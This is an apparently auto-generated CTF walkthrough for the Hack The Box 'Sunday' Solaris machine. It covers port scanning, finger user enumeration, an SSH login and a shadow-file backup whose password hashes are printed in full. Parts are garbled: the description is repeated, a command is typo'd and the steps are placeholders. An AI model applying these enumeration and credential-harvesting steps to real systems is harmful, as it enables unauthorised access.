# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20385B775862D92F`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Sunday/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Sunday/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon The finger daemon listens on port 79, and is really a relic of a time when computers were far too trusting and open. It provides status reports on logged in users. It can also provide details about a specific user and when they last logged in and from where. Finger守护进程侦听端口 79，它实际上是计算机过于信任和开放的时代的遗迹。它提供登录用户的状态报告。它还可以提供有关特定用户以及他们上次登录的时间和地点的详细信息。 Then we just need to sudo su and input the password, then get the root shell.

## Concept

1,Recon The finger daemon listens on port 79, and is really a relic of a time when computers were far too trusting and open. It provides status reports on logged in users. It can also provide details about a specific user and when they last logged in and from where. Finger守护进程侦听端口 79，它实际上是计算机过于信任和开放的时代的遗迹。它提供登录用户的状态报告。它还可以提供有关特定用户以及他们上次登录的时间和地点的详细信息。 Then we just need to sudo su and input the password, then get the root shell.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, wget, file, hashcat

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sT -p- --min-rate 5000 -oA nmap/alltcp {target_ip}
Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-03 11:08 EDT
Warning: {target_ip} giving up on port because retransmission cap hit (10).
Nmap scan report for {target_ip}
Host is up (0.096s latency).
Not shown: 61176 filtered ports, 4355 closed ports
PORT      STATE SERVICE
79/tcp    open  finger
111/tcp   open  rpcbind
22022/tcp open  unknown
65258/tcp open  unknown

nmap -sV -sC -p 79,111,22022,65258 -oA nmap/scripts {target_ip}
Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-03 11:11 EDT
Nmap scan report for {target_ip}
Host is up (0.096s latency).

PORT      STATE SERVICE   VERSION
79/tcp    open  finger    Sun Solaris fingerd
| finger: Login       Name               TTY         Idle    When    Where\x0D
| sunny    sunny                 pts/1            Thu 14:52  {target_ip}        \x0D
| sunny    sunny                 pts/2          4 Thu 13:55  {target_ip}        \x0D
| sunny    sunny                 pts/4          2 Thu 13:55  {target_ip}         \x0D
| sunny    sunny                 pts/5          8 Thu 14:52  {target_ip}         \x0D
| sunny    sunny                 pts/6         21 Thu 14:14  {target_ip}        \x0D
| sunny    sunny                 pts/7          2 Thu 14:32  {target_ip}        \x0D
| sunny    sunny                 pts/8         49 Thu 14:20  {target_ip}        \x0D
| sunny    sunny                 pts/9          9 Thu 14:28  {target_ip}        \x0D
| sammy    sammy                 pts/10           Thu 15:07  {target_ip}         \x0D
| sunny    sunny                 pts/11         1 Thu 15:06  {target_ip}         \x0D
| sammy    sammy                 pts/12         4 Thu 14:44  {target_ip}         \x0D
| sammy    sammy                 pts/13           Thu 15:10  {target_ip}        \x0D
|_sammy    sammy                 pts/14         1 Thu 15:06  {target_ip}        \x0D
111/tcp   open  rpcbind   2-4 (RPC #100000)
22022/tcp open  ssh       SunSSH 1.3 (protocol 2.0)
| ssh-hostkey:
|   1024 d2:e5:cb:bd:33:c7:01:31:0b:3c:63:d9:82:d9:f1:4e (DSA)
|_  1024 e4:2c:80:62:cf:15:17:79:ff:72:9d:df:8b:a6:c9:ac (RSA)
65258/tcp open  smserverd 1 (RPC #100155)
Service Info: OS: Solaris; CPE: cpe:/o:sun:sunos

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 40.97 seconds
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** finger @{target_ip}
No one logged on

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** inger wither@{target_ip}
Login       Name               TTY         Idle    When    Where
wither                ???

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
(wither㉿localhost)-[~/Templates/htb-labs/Sunday]
└─$ finger sunny@{target_ip}
Login       Name               TTY         Idle    When    Where
sunny           ???            ssh           {target_ip}         
                                                                                      
┌──(wither㉿localhost)-[~/Templates/htb-labs/Sunday]
└─$ finger sammy@{target_ip}
Login       Name               TTY         Idle    When    Where
sammy           ???            ssh           {target_ip}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
ssh -p 22022 sunny@{target_ip}
Password: <REDACTED_SECRET>
Last login: Thu May  3 15:25:35 2018 from {target_ip}
Sun Microsystems Inc.   SunOS 5.11      snv_111b        November 2008
sunny@sunday:~$ pwd
/export/home/sunny
sunny@sunday:~$ id
uid=65535(sunny) gid=1(other) groups=1(other)
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
sunny@sunday:/backup$ ls -l
total 2
-r-x--x--x 1 root root  53 2018-04-24 10:35 agent22.backup
-rw-r--r-- 1 root root 319 2018-04-15 20:44 shadow.backup

sunny@sunday:/backup$ cat shadow.backup
mysql:NP:::::::
openldap:*LK*:::::::
webservd:*LK*:::::::
postgres:NP:::::::
svctag:*LK*:6445::::::
nobody:*LK*:6445::::::
noaccess:*LK*:6445::::::
nobody4:*LK*:6445::::::
sammy:$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB:6445::::::
sunny:$5$iRMbpnBv$Zh7s6D7ColnogCdiVE5Flz9vCZOMkUFxklRhhaShxv3:17636::::::

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Sunday/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Sunday/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
